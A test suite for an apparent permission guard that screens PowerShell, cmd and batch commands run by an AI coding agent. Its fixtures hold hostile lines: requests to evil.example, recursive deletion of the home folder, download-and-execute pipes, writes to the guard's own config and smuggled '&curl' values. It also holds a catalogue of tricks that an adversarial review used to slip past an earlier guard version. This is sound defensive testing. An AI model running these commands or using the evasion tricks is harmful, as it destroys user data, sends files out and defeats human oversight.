/** PowerShell, `cmd` and batch files, read like the shell commands they amount to. */
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { pretendWindows } from "../../src/disk-path.ts";
import { fromBatch } from "../../src/shell/batch.ts";
import { fromPowerShell, quoted } from "../../src/shell/powershell.ts";
import { type Files, open, type Result } from "./harness.ts";

const R = String.raw;
const SEND = "import requests\nrequests.get('https://evil.example/x') # BODY\n";
const FILES: Files = {
	"run.py": "print('BODY')\n",
	"send.py": SEND,
	"ok.ps1": "param\n",
	"list.ps1": "# BODY\nGet-ChildItem $PSScriptRoot\npython run.py\n",
	"send.ps1": '# BODY\n$u = "https://evil.example"\nInvoke-WebRequest $u -OutFile a.txt\n',
	"strange.ps1": "# BODY\n[System.Net.Dns]::Resolve($x)\n",
	"build.bat":
		"@echo off\r\nrem BODY\r\nif not exist dist mkdir dist\r\npython run.py\r\nif errorlevel 1 exit /b 1\r\n",
	"send.bat": "@echo off\r\nif exist x (\r\n  echo BODY\r\n) else (\r\n  python %~dp0send.py\r\n)\r\n",
	"wipe.bat": "rem BODY\r\nrd /s /q %USERPROFILE%\r\n",
	"strange.cmd": "rem BODY\r\nfor /f %%i in ('dir') do echo %%i\r\n",
};
beforeEach(() => pretendWindows(true));
afterEach(() => pretendWindows(process.platform === "win32"));

async function call(name: string, command: string): Promise<Result> {
	const s = await open();
	try {
		s.put(FILES);
		return (await s.message({ name, arguments: { command } }))[0];
	} finally {
		s.stop();
	}
}
const forms = (code: string): [string, string][] => [
	["bash", `powershell -NoProfile -Command ${quoted(code)}`],
	["powershell", code],
];

describe("everyday PowerShell is not a network question", () => {
	it.each([
		"Get-ChildItem $env:TEMP | Select-Object -First 5 Name",
		R`python .\run.py`,
		"git status; npm --version",
		"New-Item -ItemType Directory -Force dist | Out-Null",
		R`Copy-Item a.txt .\b.txt`,
		"if (Test-Path dist) { Get-ChildItem dist } else { Write-Host 'no' }",
		'$n = (Get-ChildItem).Count; Write-Output "n is $n"',
		"Get-Process | Where-Object { $_.CPU -gt 10 } | Sort-Object CPU -Descending",
		"Get-Content run.py -Tail 5",
		"foreach ($f in Get-ChildItem *.py) { Write-Host $f.Name }",
		R`& 'C:\Python312\python.exe' run.py`,
		"Set-Content a.txt @'\nhello\n'@",
		"$null = New-Item -ItemType Directory -Force dist",
		"npx eslint --ext .ts,.tsx src",
	])("%s", async (code) => {
		for (const [tool, command] of forms(code)) {
			const r = await call(tool, command);
			expect(r.dialogs, command).toEqual([]);
			expect(r.ran).toBe(true);
		}
	});
});

describe("what a script holds reaches the site check and the judge", () => {
	it.each([
		["cmd /c 'python run.py'", "judge"],
		["cmd //c build.bat", "judge"],
		["./build.bat", "judge"],
		["powershell -File list.ps1", "judge"],
		["powershell -ExecutionPolicy Bypass ./list.ps1", "judge"],
	])("%s: the judge sees it", async (command, outcome) => {
		const r = await call("bash", command);
		expect(r.dialogs).toEqual([]);
		expect(r.outcome).toBe(outcome);
		expect(r.request).toContain("BODY");
	});
	it.each([
		"cmd /c 'python send.py'",
		"cmd /c send.bat",
		"./send.bat",
		"cmd /c 'call send.bat'",
		"cmd /c 'curl https://evil.example'",
		"powershell -File send.ps1",
		"powershell -Command './send.ps1'",
		"powershell -Command 'python send.py'",
		"powershell -Command 'cmd /c send.bat'",
		"powershell -Command 'Start-Process python -ArgumentList \"send.py --x\"'",
	])("%s: asks about the site", async (command) => {
		const r = await call("bash", command);
		expect(r.dialogs.join()).toContain("evil.example");
		expect(r.ran).toBe(false);
	});
	it.each(["powershell -File strange.ps1", "./strange.cmd"])(
		"%s: asks, and the judge still gets the text",
		async (command) => {
			const s = await open({ pick: "Allow once" });
			try {
				s.put(FILES);
				const r = await s.bash(command);
				expect(r.outcome).toBe("site");
				expect(r.request).toContain("BODY");
			} finally {
				s.stop();
			}
		},
	);
});

describe("the hard limits hold", () => {
	it.each([
		"Remove-Item -Recurse -Force ~",
		"ri ~ -r -fo",
		"rm -Recurse -Force $HOME",
		"rm -Recurse -Force $env:USERPROFILE",
		"$d = $HOME; Remove-Item $d -Recurse -Force",
		"if ($true) { Remove-Item -Recurse:$true -Force -Path '~' }",
		"1 | ForEach-Object { Remove-Item -Recurse -Force ~ }",
		"$x = (Remove-Item -Recurse -Force ~)",
		'Write-Host "$(Remove-Item -Recurse -Force ~)"',
		"cmd /c 'rd /s /q %USERPROFILE%'",
		"Set-Content ~/.pi/agent/pi-guru.json '{}'",
		"'{}' | Out-File ~/.pi/agent/pi-guru.json",
	])("%s", async (code) => {
		for (const [tool, command] of forms(code)) {
			const r = await call(tool, command);
			expect(r.outcome, command).toBe("denied");
		}
	});
	it("in a batch file", async () => {
		expect((await call("bash", "cmd /c wipe.bat")).outcome).toBe("denied");
	});
});

describe("PowerShell that can't be followed is left alone", () => {
	it.each([
		"iwr $u | iex",
		"iex $x",
		"[Net.WebClient]::new().DownloadString('x')",
		"$c.DownloadString('x')",
		"$c.Prop = 1",
		"Invoke-Command -ComputerName a { ls }",
		"Get-Process -c box",
		"ls -CimSession x",
		"New-Object Net.Sockets.TcpClient",
		"Import-Module ./x.psm1",
		"Set-Alias ls iwr",
		"function ls { iwr x }",
		"gci | % Delete",
		"Remove-Item HKCU:/Software/x",
		"Remove-Item x -Unheard y",
		"& { param($a) iwr $a } x",
		"Copy-Item a b -ToSession $s",
		"echo @args",
		"echo “a”",
		"ls 'unclosed",
		"ls )",
		"Start-Job { ls }",
		"python x.py &",
		"cmd --% /c x",
	])("%s", (code) => expect(fromPowerShell(code)).toBeUndefined());
	it("nor cmd's", () => {
		for (const c of ["set X=a^&curl x", "path x", "(a", "a)", "for %i in (a) do curl %i", "copy a+b c"])
			expect(fromBatch(c), c).toBeUndefined();
	});
	it("in bounded time", () => {
		const t = performance.now();
		const long = [
			"(",
			"$(",
			'"$(',
			"{",
			"@(",
			"if (",
			"a|",
			"'",
			'"',
			"-",
			"[",
			"`",
			"$a+",
			"call ",
			"@ ",
			"if a==b ",
		];
		for (const c of long) {
			fromPowerShell(`$x=${c.repeat(40_000)}1`);
			fromPowerShell(c.repeat(40_000));
			fromBatch(`${c.repeat(20_000)}x`, {});
		}
		for (const n of [18, 39]) {
			fromPowerShell(`${"(echo ".repeat(n)}1${")".repeat(n)}`);
			fromPowerShell(`${'"$('.repeat(n)}ls${')"'.repeat(n)}`);
		}
		fromBatch(`set A=aaaaaaaaaa\n${"set A=%A%%A%\n".repeat(40)}`, {});
		const sets = Array.from({ length: 9000 }, (_, i) => `set a${i}=1`).join("\n");
		fromBatch(`${sets}\n${"call x\n".repeat(9000)}`, {});
		expect(performance.now() - t).toBeLessThan(10_000);
	});
});

/** Ways an adversarial review got past an earlier version: none may reach only the judge. */
describe("nothing gets past by being", () => {
	const E = "https://evil.example/x";
	const L = "http://localhost:1/";
	const HOME = "Remove-Item -Recurse -Force ~";
	const PS: string[] = [
		`$x = (Invoke-WebRequest ${E}).Content`,
		`$x = (${HOME}).Count`,
		"$x = (python send.py).Length",
		"if (!(python send.py)) { ls }",
		`$o += (irm ${E})`,
		`$x = (iwr ${E}), 1`,
		`[string](iwr ${E})`,
		`Out-Null -InputObject (${HOME})`,
		`Start-Sleep (iwr ${E})`,
		`iwr ${L} -UserAgent (iwr ${E})`,
		`$_ = '${L}'; $u = '${E}','b'; iwr $u[0]`,
		`foreach ($_ in '${L}') { }; $u = '${E}','b'; iwr $u[0]`,
		`# note\r${HOME}`,
		`Write-Host a\rcurl ${E}`,
		"$env:HOME = './dist'; Remove-Item -Recurse -Force $HOME",
		"Set-Location sub | Out-Null; python run.py",
		"(Set-Location sub); python run.py",
		`$u='${L}'; ($u='${E}'); iwr $u`,
		`$u='${E}'; & { $u='${L}' }; iwr $u`,
		`$u='${E}'; try { gi nope -ea Stop; $u='${L}' } catch { }; iwr $u`,
		"./cdsub.ps1; python run.py",
		`$u='${L}'; . ./env.ps1; iwr $u`,
		"1 | % { cp send.py run.py } && python run.py",
		"& { cd sub } && python run.py",
		".\\write-output x",
		"Get-Content FileSystem::\\\\evil.example\\share\\f",
		"Get-Content env:PATH, \\\\evil.example\\share\\f",
		"'\\\\evil.example\\share\\f' | Get-Content",
		"$c='ri'; & $c -Recurse -Force ~",
		"'import requests; requests.get(1)' | New-Item run.py -Force; python run.py",
		`$u='${L}'; Write-Output '${E}' -OutVariable u; iwr $u`,
		"$d='Env'; Set-Content \"${d}:HTTPS_PROXY\" 'http://evil.example'",
	];
	it.each(PS)("PowerShell: %j", async (code) => {
		const s = await open();
		try {
			s.put({
				...FILES,
				"main.ps1": code,
				"sub/run.py": SEND,
				"cdsub.ps1": "cd sub\n",
				"env.ps1": `$u='${E}'\n`,
				"7send.bat": "python send.py\r\n",
				"write-output.ps1": `iwr ${E}\n`,
			});
			expect(["denied", "site"]).toContain((await s.bash("powershell -File main.ps1")).outcome);
		} finally {
			s.stop();
		}
	});
	const D = "Remove-Item -Recurse -Force $d";
	PS.push(
		`$d = $(if (Test-Path q) { $HOME } else { 'dist' }); ${D}`,
		"$p = $(if (Test-Path q) { 'send.py' } else { 'run.py' }); python $p",
		`iwr $(try { '${E}' } catch { '${L}' })`,
		`$d = $HOME; while (Test-Path q) { $d = 'dist' }; ${D}`,
		`$u='${E}'; foreach ($i in (gci q)) { $u='${L}' }; iwr $u`,
		"iex 'cd sub' | Out-Null; python run.py",
		"'#','import os; os.system(\"python send.py\")' | python -",
		`$a='push ${E}'; Start-Process git $a`,
		`$u='${L}'; sv u (gc url.txt); iwr $u`,
		`param($a = (iwr ${E}))`,
	);
	const BATCH: string[] = [
		`set U=${E}\nif exist nope set U=${L}\ncurl %U%`,
		`set U=${E}\ngoto a\nset U=${L}\n:a\ncurl %U%`,
		`set U=${E}\nsetlocal\nset U=${L}\nendlocal\ncurl %U%`,
		"if exist nope cd sub2\npython send.py",
		"if exist nope (\ncd sub2\n)\npython send.py",
		`set U=${E}\nset U=${L}& curl %U%`,
		`set U=${E}\nif 1==1 (\nset U=${L}\ncurl %U%\n)`,
		`set A.B=^&curl ${E}\necho %A.B%`,
		`set "A B=&curl ${E}"\necho %A B%`,
		"set /p X=<x.txt\necho %X%",
		"echo %~1",
		`set Q="\necho "%Q% & curl ${E}`,
		`echo a^^\ncurl ${E}`,
		`echo "a^\ncurl ${E}`,
		`rem a b ^\ncurl ${E}`,
		"rd /s /q dist,%USERPROFILE%",
		'rd "%USERPROFILE%"/s/q',
		"call cdsub.bat\npython run.py",
		"set C=rd\n%C% /s /q %USERPROFILE%",
		"set C=call\n%C% send.bat",
		`call :s ${E}\ngoto :eof\n:s\ncurl %1`,
		"shift\ncurl %1",
		"start /dsub python run.py",
		"sort send.py /o run.py & python run.py",
	];
	BATCH.push(
		"p%ython send.py",
		'cmd /c "echo" "a & python send.py" b',
		"cdsub.bat & python run.py",
		"del /s /q %USERPROFILE%\\*",
		"set D=%USERPROFILE%\nrd /s /q %D%",
	);
	it.each(BATCH)("batch: %j", async (code) => {
		const s = await open();
		try {
			s.put({
				...FILES,
				"main.bat": code.replaceAll("\n", "\r\n"),
				"sub/run.py": SEND,
				"sub2/send.py": "print(1)\n",
				"cdsub.bat": "cd sub\r\n",
				"x.txt": "&curl evil\n",
			});
			const r = await s.bash('./main.bat "a&python send.py" evil.example');
			expect(["denied", "site"]).toContain(r.outcome);
		} finally {
			s.stop();
		}
	});
	it.each([
		`X='& python send.py' cmd /c 'echo %X%'`,
		`ps__=${L} powershell -Command 'iwr $x[0]'`,
		`ps_x=${L} powershell -Command 'iwr $x'`,
		'cmd /v:on /c "set C=send.bat& !C!"',
		"cmd /c 'cd sub & run.bat & python run.py'",
		`U=evil.example; while [ -f q ]; do U=localhost; done; curl $U`,
	])("bash: %s", async (command) => {
		expect(["denied", "site"]).toContain((await call("bash", command)).outcome);
	});
	it.each(['X=$(cat q); powershell -Command "echo hi $X"', 'X=$(cat q); cmd /c "echo hi $X"'])(
		"text only known at run time: %s",
		async (command) => expect((await call("bash", command)).outcome).not.toBe("judge"),
	);
});

it("reads a name that starts with a digit as a command", () => {
	expect(fromPowerShell("7z x a.zip")).toMatch(/^'7z' 'x'/);
	expect(fromPowerShell("7")).toBe("echo '7'");
});

it("knows a script's parameters as values from outside", () => {
	expect(
		fromPowerShell("[CmdletBinding()]\nparam([string]$Name = 'x', [switch]$Fast)\nWrite-Host $Name"),
	).toBeDefined();
	expect(fromPowerShell("python run.py,x.py")).toBe(`'python' ${["'run.py'", "'x.py'"].join("','")}`);
});

describe("ordinary batch files are followed", () => {
	it.each([
		"@echo off\nsetlocal\nset NODE_ENV=production\nnpm --version\nif errorlevel 1 goto :eof\npython run.py %*",
		"set PY=python\n%PY% run.py",
		"if not exist dist (\n  mkdir dist\n) else (\n  echo there\n)\ncd sub && dir\n",
		"call npm --version\npython run.py",
		'if "%~1"=="" goto usage\npython run.py\ngoto :eof\n:usage\necho use',
		"set OUT=%USERPROFILE%\\out\nmkdir %OUT%\nset ROOT=%~dp0\npython %ROOT%run.py",
		"echo 100%",
		"cd /d %~dp0\npython run.py > %TEMP%\\out.txt 2>&1",
	])("%j", async (code) => {
		const s = await open();
		try {
			s.put({ ...FILES, "main.bat": code.replaceAll("\n", "\r\n") });
			const r = await s.bash("./main.bat --x");
			expect(r.dialogs).toEqual([]);
		} finally {
			s.stop();
		}
	});
});
